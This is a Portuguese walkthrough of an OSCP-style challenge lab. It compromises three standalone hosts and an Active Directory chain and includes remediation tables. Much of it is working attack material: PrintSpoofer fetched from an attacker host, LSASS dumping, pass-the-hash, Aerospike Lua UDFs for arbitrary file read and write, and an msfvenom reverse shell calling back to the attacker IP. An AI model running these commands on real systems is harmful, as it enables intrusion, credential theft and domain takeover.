---
tags: [pentest, ctf, writeup, offsec, active-directory, windows, linux]
alvo: "192.168.131.141–145 / 10.10.131.140–142"
hostname: "oscp.exam"
plataforma: "OffSec — Challenge Labs"
servico: "WinRM, Aerospike, WiFi-Mouse, .git-exposto, SMB/AD"
cve: "CVE-2020-13151, EDB-49601"
nivel: "Medium"
status: "rooted"
data: "2026-09-29"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Challenge 4 OSCP A · Set Alfa (6 máquinas)

> **Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `49601_py3.py` (exploit WiFi Mouse portado para Python3), `read_file.lua`, `write_file.lua` (UDFs Aerospike), `getproof.ps1` (PS via schtasks zachary).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [MS01 — foothold e pivô AD](#ms01--foothold-e-pivô-ad)
- [Aero — Aerospike RCE](#aero--aerospike-rce)
- [Crystal — .git exposto](#crystal--git-exposto)
- [Hermes — WiFi Mouse RCE](#hermes--wifi-mouse-rce)
- [MS02 — lateral movement interno](#ms02--lateral-movement-interno)
- [DC01 — Domain Controller](#dc01--domain-controller)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
MS01 (creds fornecidas) → WinRM → SeImpersonatePrivilege → PrintSpoofer → Admin local
  → lsassy → celia.almeda hash
    → netsh portproxy → MS02 (Pass-the-Hash) → windows.old SAM → tom_admin hash
      → netsh portproxy → DC01 (Pass-the-Hash) → Domain Admin → proof.txt

Aero → Aerospike 5.1.0.1 (CVE-2020-13151) → UDF Lua leitura/escrita → cron gravável → root
Crystal → .git exposto → credencial em commit → SSH stuart → ZIP crack → chloe → sudo ALL → root
Hermes → WiFi Mouse EDB-49601 (Python3 fix) → shell offsec → PuTTY registry → zachary → schtasks → proof.txt
```

**Resumo executivo:** O set Alfa combina 3 máquinas Linux/Windows independentes (Aero, Crystal, Hermes) com um ambiente Active Directory de 3 hosts (MS01→MS02→DC01). O foothold AD usa credenciais fornecidas pelo enunciado; a escalação explora SeImpersonatePrivilege via PrintSpoofer. O pivô para a rede interna é feito com netsh portproxy nativo (sem Ligolo, bloqueado pelo Defender), e o comprometimento do DC vem de hashes extraídos de `windows.old` no MS02.

---

## Como pensar neste alvo

- **Observação inicial:** O enunciado entrega credenciais para MS01 (`Eric.Wallows / EricLikesRunning800`). Isso é a porta de entrada AD — não perder tempo enumerando MS01 como se fosse blind.
- **Restrição:** MS02 e DC01 estão na rede interna `10.10.131.0/24`, inacessíveis diretamente. Ligolo-ng é bloqueado pelo Defender, então o pivô usa `netsh interface portproxy` nativo do Windows.
- **Pergunta ofensiva:** "Qual hash posso roubar do MS01 para mover lateralmente para a rede interna?"
- **Hipótese:** Um usuário de domínio com sessão ativa no MS01 terá o hash em memória via lsassy.
- **Teste → resultado:** lsassy retornou `celia.almeda` com hash NTLM → Pass-the-Hash no MS02 via portproxy funcionou.
- **Próxima pergunta:** "O MS02 tem algo que exponha mais hashes ou acesso ao DC?"
- **Resultado:** `windows.old\Windows\System32\SAM` legível por `celia.almeda` → `tom_admin` hash → DC01 comprometido.

Para as máquinas independentes, a ordem de prioridade foi: Aero (Aerospike é serviço incomum, alta chance de CVE), Crystal (`.git` exposto indica erro de config — fácil), Hermes (WiFi Mouse é aplicação estranha — provavelmente CVE de RCE).

---

## Conceitos para iniciante total

### SeImpersonatePrivilege + PrintSpoofer

- **O que é:** `SeImpersonatePrivilege` é um privilégio Windows que permite a um processo "se passar por" outro usuário após autenticação. Serviços web (IIS, MSSQL) recebem esse privilégio por padrão.
- **Por que o bug existe:** O Windows permite que o processo com esse privilégio capture um token de autenticação de qualquer usuário que se conecte a ele — incluindo SYSTEM, via named pipes.
- **Efeito prático:** Qualquer serviço com esse privilégio pode escalar para SYSTEM usando ferramentas como PrintSpoofer, que força o spooler de impressão a autenticar em um pipe controlado pelo atacante.
- **Analogia:** É como se um segurança de prédio pudesse pegar o crachá de qualquer pessoa que passasse pela catraca — incluindo o CEO.

### Pass-the-Hash (PtH)

- **O que é:** Autenticação Windows usando o hash NTLM da senha em vez da senha em texto claro.
- **Por que o bug existe:** O protocolo NTLM usa o hash diretamente no handshake de autenticação — conhecer o hash equivale a conhecer a senha para fins de autenticação em rede.
- **Efeito prático:** Após roubar um hash (via lsassy, secretsdump, SAM dump), é possível autenticar em qualquer serviço NTLM (SMB, WinRM) sem crackear a senha.

### netsh portproxy (pivô sem ferramentas externas)

- **O que é:** Funcionalidade nativa do Windows que redireciona conexões TCP de uma porta local para outro host:porta.
- **Por que é útil:** Quando ferramentas de pivô (Ligolo, Chisel) são bloqueadas pelo AV/EDR, o `netsh` já está disponível sem upload de binário.
- **Efeito prático:** `netsh portproxy add v4tov4 listenport=9985 ... connectaddress=10.10.131.142 connectport=5985` faz a máquina atacante enxergar o WinRM do MS02 como se fosse uma porta do MS01.

### Aerospike UDF (User Defined Functions)

- **O que é:** Aerospike permite registrar funções Lua que rodam dentro do servidor de banco de dados — com acesso ao sistema de arquivos do servidor.
- **Por que o bug existe:** O CVE-2020-13151 não exige autenticação para registrar e executar UDFs. A Lua tem `io.open` e `os.execute` disponíveis por padrão.
- **Efeito prático:** Leitura e escrita arbitrária de arquivos como o usuário do processo Aerospike (`aero`).

### .git exposto em servidor web

- **O que é:** Quando a pasta `.git` de um repositório Git está acessível via HTTP, qualquer pessoa pode baixar o histórico completo de commits, incluindo versões anteriores de arquivos.
- **Por que o bug existe:** Desenvolvedor fez deploy direto de uma pasta que continha o repositório, sem bloquear `.git/` no servidor web.
- **Efeito prático:** Credenciais removidas em um "Security Update" ainda existem em commits anteriores — totalmente recuperáveis com `git show <hash>`.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP atacante (tun0) | `192.168.45.167` |
| MS01 (externo + interno) | `192.168.131.141` / `10.10.131.141` |
| MS02 (interno) | `10.10.131.142` (via portproxy MS01:9985) |
| DC01 (interno) | `10.10.131.140` (via portproxy MS01:8985) |
| Aero | `192.168.131.143` |
| Crystal | `192.168.131.144` |
| Hermes | `192.168.131.145` |
| Domínio AD | `oscp.exam` |
| Credenciais fornecidas | `Eric.Wallows / EricLikesRunning800` (MS01) |
| Ferramentas usadas | `nmap, evil-winrm, nxc, impacket, PrintSpoofer64, aerospike-py, msfvenom, zip2john, john, sshpass` |
| PrintSpoofer64 | `/root/Documentos/PENTEST_TOOLS/PRIVESC_WINDOWS/PrintSpoofer64.exe` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |

---

## MS01 — foothold e pivô AD

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.141
```

**Saída obtida:**

```
22/tcp   open  ssh
80/tcp   open  http
81/tcp   open  hosts2-ns
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3306/tcp open  mysql
5985/tcp open  wsman
```

**O que observar:** Porta 5985 (WinRM) aberta + credenciais no enunciado → acesso direto.

### Fase 2 — Initial Access (WinRM)

```bash
evil-winrm -i 192.168.131.141 -u 'Eric.Wallows' -p 'EricLikesRunning800'
```

```powershell
whoami /priv | findstr /i seimpersonate
# SeImpersonatePrivilege   Impersonate a client after authentication   Enabled
ipconfig | findstr /i "10\."
# IPv4 Address: 10.10.131.141  ← dual-homed, rede interna acessível
```

### Fase 3 — Privilege Escalation (PrintSpoofer → Admin)

```bash
# No Kali: servir PrintSpoofer via HTTP
cp /root/Documentos/PENTEST_TOOLS/PRIVESC_WINDOWS/PrintSpoofer64.exe /tmp/PS64.exe
python3 -m http.server 8080 -d /tmp/ &
```

```powershell
# No evil-winrm:
iwr http://192.168.45.167:8080/PS64.exe -OutFile C:\Windows\Temp\PS64.exe
C:\Windows\Temp\PS64.exe -c "cmd /c net localgroup Administrators Eric.Wallows /add"
# [+] Found privilege: SeImpersonatePrivilege
# [+] Named pipe listening...
# [+] CreateProcessAsUser() OK
net localgroup Administrators
# OSCP\eric.wallows  ← adicionado com sucesso
```

### Fase 4 — Post-Exploitation (lsassy → hashes de domínio)

```bash
nxc smb 192.168.131.141 -u 'Eric.Wallows' -p 'EricLikesRunning800' -M lsassy
```

```
LSASSY   192.168.131.141  OSCP\celia.almeda   e728ecbadfb02f51ce8eed753f3ff3fd
LSASSY   192.168.131.141  MS01\Mary.Williams  9a3121977ee93af56ebd0ef4f527a35e
```

### Fase 5 — Pivô para rede interna (netsh portproxy)

```powershell
# No evil-winrm como Eric.Wallows (agora admin):
netsh interface portproxy add v4tov4 listenport=9985 listenaddress=0.0.0.0 connectport=5985 connectaddress=10.10.131.142
netsh interface portproxy add v4tov4 listenport=8985 listenaddress=0.0.0.0 connectport=5985 connectaddress=10.10.131.140
netsh interface portproxy add v4tov4 listenport=9445 listenaddress=0.0.0.0 connectport=445  connectaddress=10.10.131.142
```

MS01 agora atua como proxy: conexões do Kali para `192.168.131.141:9985` chegam em `MS02:5985`, e para `192.168.131.141:8985` chegam em `DC01:5985`.

---

## Aero — Aerospike RCE

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.143
```

**Saída obtida:**

```
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
81/tcp   open  http
443/tcp  open  https
3000/tcp open  ppp
3001/tcp open  nessus
3003/tcp open  cgms       ← Aerospike Database
3306/tcp open  mysql
5432/tcp open  postgresql
```

**O que observar:** Porta 3003 = Aerospike. Porta 3000 = API do Aerospike. CVE-2020-13151 afeta versões ≤ 5.1.0.3.

### Fase 2 — Verificação da versão

```python
import aerospike
client = aerospike.client({'hosts': [('192.168.131.143', 3000)], 'policies': {'timeout': 8000}}).connect()
print(client.info_all('version'))
# 'Aerospike Community Edition build 5.1.0.1'  ← vulnerável
```

### Fase 3 — Exploração (CVE-2020-13151 — UDF Lua sem autenticação)

Criar `read_file.lua`:

```lua
function readFile(rec, path)
  local f = io.open(path, "r")
  if f then
    local content = f:read("*a")
    f:close()
    return content
  end
  return "file_not_found"
end
```

```python
client.udf_put('read_file.lua')
client.put(('test', 'flags', 'key1'), {'v': 1})
result = client.apply(('test', 'flags', 'key1'), 'read_file', 'readFile', ['/home/aero/local.txt'])
print(result)
```

**Saída:**

```
1fbbf2cd9f71b4bb46fb7533fe48a60c   ← local.txt
```

Confirmar vetor de privesc via leitura do crontab:

```python
result = client.apply(('test', 'flags', 'key1'), 'read_file', 'readFile', ['/etc/crontab'])
# */1 * * * * root /root/aerospike.sh
```

`/root/aerospike.sh` executa `/opt/aerospike/bin/asadm` como root. O arquivo `asadm` começa com `#!/usr/bin/env python2.7` e pertence ao usuário `aero` → gravável via UDF.

### Fase 5 — Escalação (cron gravável → root)

Criar `write_file.lua`:

```lua
function writeFile(rec, path, content)
  local f = io.open(path, "w")
  if f then f:write(content); f:close(); return "ok" end
  return "error"
end
```

```python
payload = '''#!/usr/bin/env python2.7
import shutil, os
shutil.copy("/root/proof.txt", "/var/www/html/proof.txt")
os.chmod("/var/www/html/proof.txt", 0o644)
'''
client.udf_put('write_file.lua')
client.apply(('test', 'flags', 'key5'), 'write_file', 'writeFile', ['/opt/aerospike/bin/asadm', payload])
```

Aguardar até 60s (próxima execução do cron) e buscar via HTTP:

```bash
curl http://192.168.131.143/proof.txt
```

**Flag de root:**

```
50656f47a1da776dbf522d20ecc212b2
```

---

## Crystal — .git exposto

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.144
```

**Saída obtida:**

```
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http (Apache 2.4.52)
```

Nmap com `-sC -sV` revela:

```
| http-git:
|   192.168.131.144:80/.git/
|   Git repository found!
|   Last commit message: Security Update
```

**O que observar:** "Security Update" é o nome clássico de um commit que remove credenciais — as credenciais antigas ainda estão no histórico.

### Fase 2 — Enumeração (.git)

```bash
wget -r --no-parent -R "index.html*" "http://192.168.131.144/.git/" -P /tmp/crystal_git/
cd /tmp/crystal_git/192.168.131.144
git log --oneline
```

**Saída:**

```
44a055d Security Update
621a2e7 Create database.php
...
```

```bash
git show 44a055daf7a0cd777f28f444c0d29ddf3ff08c54
```

```diff
-    private $username = "stuart@challenge.lab";
-    private $password = "BreakingBad92";
+    private $username = "";
+    private $password = "";
```

### Fase 3 — Exploração (SSH com credenciais)

```bash
ssh stuart@192.168.131.144  # senha: BreakingBad92
cat ~/local.txt
```

**Flag de usuário:**

```
c83b2fa5a27f1b188993c4d1915cb25b
```

### Fase 5 — Escalação (ZIP crack → chloe → sudo ALL)

```bash
scp stuart@192.168.131.144:/opt/backup/sitebackup3.zip /tmp/crystal_backup.zip
zip2john /tmp/crystal_backup.zip > /tmp/crystal_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/crystal_hash.txt
# codeblue
7z x /tmp/crystal_backup.zip -o/tmp/crystal_extracted/ -p'codeblue'
grep -r -i 'password\|secret' /tmp/crystal_extracted/joomla/configuration.php
```

**Saída:**

```
public $password = 'Password@1';
public $secret   = 'Ee24zIK4cDhJHL4H';   ← senha do usuário chloe
```

```bash
# No SSH como stuart:
su chloe          # senha: Ee24zIK4cDhJHL4H
sudo -l           # (ALL : ALL) ALL
echo 'Ee24zIK4cDhJHL4H' | sudo -S cat /root/proof.txt
```

**Flag de root:**

```
881b2e5d1c7b160ac110f20ff672d8ee
```

---

## Hermes — WiFi Mouse RCE

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.145
```

**Saída obtida:**

```
21/tcp   open  ftp
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
1978/tcp open  unisql      ← WiFi Mouse
3389/tcp open  ms-wbt-server
7680/tcp open  pando-pub
```

**O que observar:** Porta 1978 = WiFi Mouse 1.7.8.5 → EDB-49601 (RCE sem autenticação).

### Fase 3 — Exploração (EDB-49601 portado para Python3)

O exploit original é Python2 — `str.decode("hex")` não existe em Python3. Correção:

```python
# Substituir todas as ocorrências de:
"<hex_string>".decode("hex")
# Por:
bytes.fromhex("<hex_string>")
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.167 LPORT=4444 -f exe -o /tmp/payload.exe
python3 -m http.server 8080 -d /tmp/ &
```

Listener Python (nc com redirecionamento não permite envio de comandos):

```python
import socket, time, subprocess

s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', 4444)); s.listen(1); s.settimeout(25)

subprocess.Popen(['python3', '49601_py3.py', '192.168.131.145', '192.168.45.167:8080', 'payload.exe'],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

conn, addr = s.accept()
conn.settimeout(6)

def send(cmd):
    conn.send((cmd + '\r\n').encode()); time.sleep(3)
    out = b""
    try:
        while True:
            chunk = conn.recv(4096)
            if not chunk: break
            out += chunk
    except: pass
    return out.decode('utf-8', errors='replace')
```

Shell recebida como `oscp\offsec`.

### Fase 4 — Pós-exploração

```python
print(send('whoami'))          # oscp\offsec
print(send('type C:\\Users\\offsec\\Desktop\\local.txt'))
```

**Flag de usuário:**

```
ec0d6683a4abf3fc94b0a8f47c1a98d2
```

```python
print(send('reg query "HKCU\\Software\\SimonTatham\\PuTTY\\Sessions" /s'))
```

**Saída:**

```
HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions
  zachary    REG_SZ    "&('C:\Program Files\PuTTY\plink.exe') -pw 'Th3R@tC@tch3r' zachary@..."
```

**Credencial:** `zachary / Th3R@tC@tch3r`

### Fase 5 — Escalação (schtasks como zachary → proof.txt)

> **Nota:** `C:\Windows\Temp` é restrito para `offsec`. Usar `%TEMP%` do usuário (`AppData\Local\Temp`) para o script e `C:\Users\Public\` para o output (world-writable).

```python
ps_script = 'Copy-Item C:\\Users\\Administrator\\Desktop\\proof.txt C:\\Users\\Public\\pf.txt; icacls C:\\Users\\Public\\pf.txt /grant Everyone:F'
send(f'powershell -c "\'{ps_script}\' | Out-File C:\\Users\\offsec\\AppData\\Local\\Temp\\gp.ps1 -Encoding ASCII"')
send('schtasks /create /tn GP3 /tr "powershell -ep bypass -f C:\\Users\\offsec\\AppData\\Local\\Temp\\gp.ps1" /sc ONCE /sd 01/01/2000 /st 00:00 /ru zachary /rp Th3R@tC@tch3r /f')
send('schtasks /run /tn GP3')
# aguardar ~6s
print(send('type C:\\Users\\Public\\pf.txt'))
```

**Flag de root:**

```
ba5cec5ee65c3858203205cc455755e7
```

---

## MS02 — lateral movement interno

### Fase 2 — Acesso via Pass-the-Hash (portproxy → WinRM)

```bash
evil-winrm -i 192.168.131.141 -u 'celia.almeda' -H 'e728ecbadfb02f51ce8eed753f3ff3fd' -P 9985
```

```powershell
whoami   # oscp\celia.almeda
hostname # MS02
```

### Fase 5 — Escalação (windows.old SAM dump)

```powershell
# Verificar existência — usar Get-ChildItem com -Filter (dir falha silenciosamente):
Get-ChildItem C:\windows.old\Windows\System32\ -Filter "SAM"
# Confirma: SAM  57344 bytes

cd C:\windows.old\Windows\System32
download SAM
download SYSTEM
```

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

**Hashes obtidos:**

| Usuário | Hash NTLM |
|---|---|
| Administrator | `31d6cfe0d16ae931b73c59d7e0c089c0` |
| **tom_admin** | **`4979d69d4ca66955c075c41cf45f24dc`** |
| Cheyanne.Adams | `b3930e99899cb55b4aefef9a7021ffd0` |
| David.Rhys | `9ac088de348444c71dba2dca92127c11` |
| Mark.Chetty | `92903f280e5c5f3cab018bd91b94c771` |

---

## DC01 — Domain Controller

### Fase 2 — Acesso via Pass-the-Hash (portproxy → WinRM)

```bash
evil-winrm -i 192.168.131.141 -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc' -P 8985
```

```powershell
whoami   # oscp\tom_admin
hostname # DC01
type C:\Users\Administrator\Desktop\proof.txt
```

**Flag de root (DC01):**

```
a79cf4f2a58803871b7c95fca3d1e37a
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| lsassy retorna exceção no primeiro run | `Eric.Wallows` não era admin ainda | Rodar lsassy após PrintSpoofer elevar ao grupo Administrators |
| `dir C:\windows.old\...\SAM` retorna vazio sem erro | `dir` falha silenciosamente em alguns paths; `2>nul` suprime o erro | Usar `Get-ChildItem -Filter "SAM"` que exibe corretamente |
| impacket-secretsdump via portproxy SMB não funciona | Impacket não suporta porta não-padrão para SMB via `-port` nesse contexto | Baixar SAM/SYSTEM via evil-winrm download e rodar LOCAL |
| EDB-49601.py falha com `AttributeError: 'str' has no attribute 'decode'` | Exploit escrito em Python2 usando `.decode("hex")` | Substituir todas as ocorrências por `bytes.fromhex()` |
| Shell do Hermes conecta mas nc com `> arquivo` não permite enviar comandos | nc com redirecionamento é unidirecional | Usar listener Python com `socket.recv/send` em loop |
| schtasks falha com "Mandatory option 'sc' is missing" | Aspas aninhadas no `/tr` confundem o parser do schtasks | Colocar o comando em arquivo `.ps1` e referenciar o arquivo no `/tr` |
| `C:\Windows\Temp` inacessível para escrita por `offsec` | Permissões restritivas | Usar `C:\Users\offsec\AppData\Local\Temp` (TEMP do usuário, sempre gravável) e `C:\Users\Public\` para output |
| Aerospike writeFile sobrescreve asadm mas cron demora | Cron roda a cada minuto exato | Aguardar até 65s após a escrita antes de fazer `curl` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SeImpersonatePrivilege → SYSTEM (MS01) | Serviço web rodando com conta que tem esse privilégio; impersonation não restrito | Rodar serviços web com contas mínimas (sem SeImpersonatePrivilege); usar AppLocker para bloquear PrintSpoofer |
| Hash em memória via lsassy (MS01) | Credential caching habilitado no LSASS | `HKLM\SYSTEM\...\lsa\RunAsPPL=1`; usar Credential Guard; desabilitar WDigest |
| windows.old com SAM legível (MS02) | Diretório `windows.old` deixado após atualização de SO, sem remoção e sem ACL restritiva | Remover `windows.old` após upgrades; restringir leitura a SYSTEM/Administrators |
| netsh portproxy expõe rede interna | Regras de firewall permitem WinRM (5985) de qualquer origem na interface externa | Restringir WinRM a IPs específicos; segmentar rede interna com VLAN; remover portproxy pós-uso |
| Aerospike sem autenticação (Aero) | Aerospike Community Edition não tem autenticação por padrão | Habilitar `enable-security true` no aerospike.conf; desabilitar `lua.user-path` ou restringir UDFs |
| Cron job gravável pelo dono (Aero) | `/opt/aerospike/bin/asadm` pertencia ao usuário `aero`, mas era executado por root | Arquivo de cron deve referenciar binários owned por root; usar imutabilidade (`chattr +i`) |
| .git exposto (Crystal) | Deploy direto da pasta de desenvolvimento sem bloquear `.git/` no Apache/Nginx | `Deny from all` em `.htaccess` ou bloco `<Directory .git>`; usar CI/CD sem deploy do repo inteiro |
| Credencial em histórico de commit (Crystal) | Dev removeu credencial mas não purgou o histórico com `git filter-repo` | Usar `git filter-repo` para purgar segredos do histórico; rotacionar credencial imediatamente |
| WiFi Mouse sem autenticação (Hermes) | Porta 1978 aceita comandos sem qualquer verificação de origem | Firewall para bloquear porta 1978; atualizar para versão corrigida ou desinstalar |
| Credencial em registro PuTTY (Hermes) | Sessão PuTTY salva senha em texto claro em `HKCU\...\PuTTY\Sessions` | Nunca salvar senhas no PuTTY; usar chave SSH; limpar sessões salvas periodicamente |

---

## Glossário

- **WinRM** — Windows Remote Management; protocolo que permite execução de comandos remotos no Windows (porta 5985 HTTP, 5986 HTTPS). `evil-winrm` é o cliente Linux mais usado.
- **SeImpersonatePrivilege** — privilégio Windows que permite a um processo impersonar tokens de autenticação de outros usuários, incluindo SYSTEM.
- **PrintSpoofer** — ferramenta que abusa do serviço de spooler de impressão para forçar SYSTEM a autenticar em um named pipe controlado, usando SeImpersonatePrivilege para escalar.
- **Pass-the-Hash (PtH)** — técnica de autenticação NTLM usando o hash da senha em vez da senha em texto claro.
- **lsassy** — módulo do NetExec (nxc) que extrai credenciais da memória do processo LSASS remotamente.
- **netsh portproxy** — funcionalidade nativa Windows de redirecionamento TCP, útil para pivoting quando ferramentas externas são bloqueadas.
- **LSASS** — Local Security Authority Subsystem Service; processo Windows que gerencia autenticação e armazena credenciais em memória.
- **windows.old** — diretório criado automaticamente pelo Windows ao fazer upgrade de versão, contendo a instalação anterior incluindo o SAM.
- **SAM (Security Account Manager)** — banco de dados local do Windows com hashes de senhas de usuários locais.
- **impacket-secretsdump** — ferramenta do Impacket que extrai hashes de SAM, SYSTEM e NTDS.dit (AD).
- **Aerospike UDF** — User Defined Functions registradas no servidor Aerospike em Lua; permitem execução de código no contexto do servidor.
- **CVE-2020-13151** — vulnerabilidade no Aerospike ≤ 5.1.0.3 que permite execução de UDFs sem autenticação via porta 3000.
- **EDB-49601** — exploit do Exploit-DB para WiFi Mouse 1.7.8.5, RCE sem autenticação via porta 1978.
- **Portproxy** — abreviação de `netsh interface portproxy`; veja *netsh portproxy* acima.
- **PuTTY Sessions registry** — chave de registro `HKCU\Software\SimonTatham\PuTTY\Sessions` onde o PuTTY salva configurações de sessão, podendo incluir senhas em texto claro.
- **schtasks** — ferramenta Windows para criar e gerenciar tarefas agendadas; permite executar comandos como outro usuário se as credenciais forem fornecidas com `/ru`/`/rp`.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo sem acesso físico.
- **Hash NTLM** — resultado de uma função de hash (MD4) aplicada à senha Unicode; usado pelo protocolo NTLM para autenticação.

---

## Checklist final

- [x] Scan de portas completo em todas as 6 máquinas antes de avançar
- [x] Credenciais fornecidas testadas imediatamente (MS01 WinRM)
- [x] `whoami /priv` verificado imediatamente após cada shell Windows
- [x] SeImpersonatePrivilege → PrintSpoofer antes de qualquer outra escalação
- [x] lsassy rodado após elevação para coletar hashes de domínio
- [x] netsh portproxy configurado antes de tentar acessar rede interna
- [x] `Get-ChildItem` usado em vez de `dir` para enumerar paths com permissões especiais
- [x] windows.old verificado no MS02 como fonte alternativa de SAM
- [x] Aerospike: versão verificada antes de tentar exploit
- [x] .git: commit "Security Update" inspecionado antes de qualquer fuzzing
- [x] ZIP: zip2john + john antes de tentar senhas manualmente
- [x] EDB-49601: portado para Python3 antes de executar
- [x] PuTTY registry verificado imediatamente após shell no Hermes
- [x] schtasks: script em arquivo separado (evitar problemas com aspas aninhadas)
- [x] Diretório gravável verificado antes de usar `C:\Windows\Temp`
- [x] Todas as flags lidas e registradas com `cat` / `type` real

---

## Cadeia de exploração resumida

```
[MS01] WinRM (creds) → SeImpersonatePrivilege → PrintSpoofer → Admin local
  → lsassy → celia.almeda:e728ecbadfb02f51ce8eed753f3ff3fd
    → netsh portproxy (MS01:9985→MS02:5985 / MS01:8985→DC01:5985)
      → [MS02] evil-winrm PtH → windows.old SAM → tom_admin:4979d69d4ca66955c075c41cf45f24dc
        → [DC01] evil-winrm PtH → proof.txt  ✓ a79cf4f2a58803871b7c95fca3d1e37a

[Aero]    Aerospike 5.1.0.1 → UDF Lua (sem auth) → readFile local.txt ✓
          → writeFile asadm (owned by aero) → cron root → proof.txt ✓
          local.txt: 1fbbf2cd9f71b4bb46fb7533fe48a60c
          proof.txt: 50656f47a1da776dbf522d20ecc212b2

[Crystal] .git exposto → commit "Security Update" → stuart:BreakingBad92 → SSH
          → /opt/backup/*.zip → zip2john → codeblue → joomla config → chloe:Ee24zIK4cDhJHL4H
          → sudo ALL → proof.txt ✓
          local.txt: c83b2fa5a27f1b188993c4d1915cb25b
          proof.txt: 881b2e5d1c7b160ac110f20ff672d8ee

[Hermes]  WiFi Mouse 1978 (EDB-49601 py3) → shell offsec
          → PuTTY registry → zachary:Th3R@tC@tch3r
          → schtasks /ru zachary → proof.txt ✓
          local.txt: ec0d6683a4abf3fc94b0a8f47c1a98d2
          proof.txt: ba5cec5ee65c3858203205cc455755e7
```
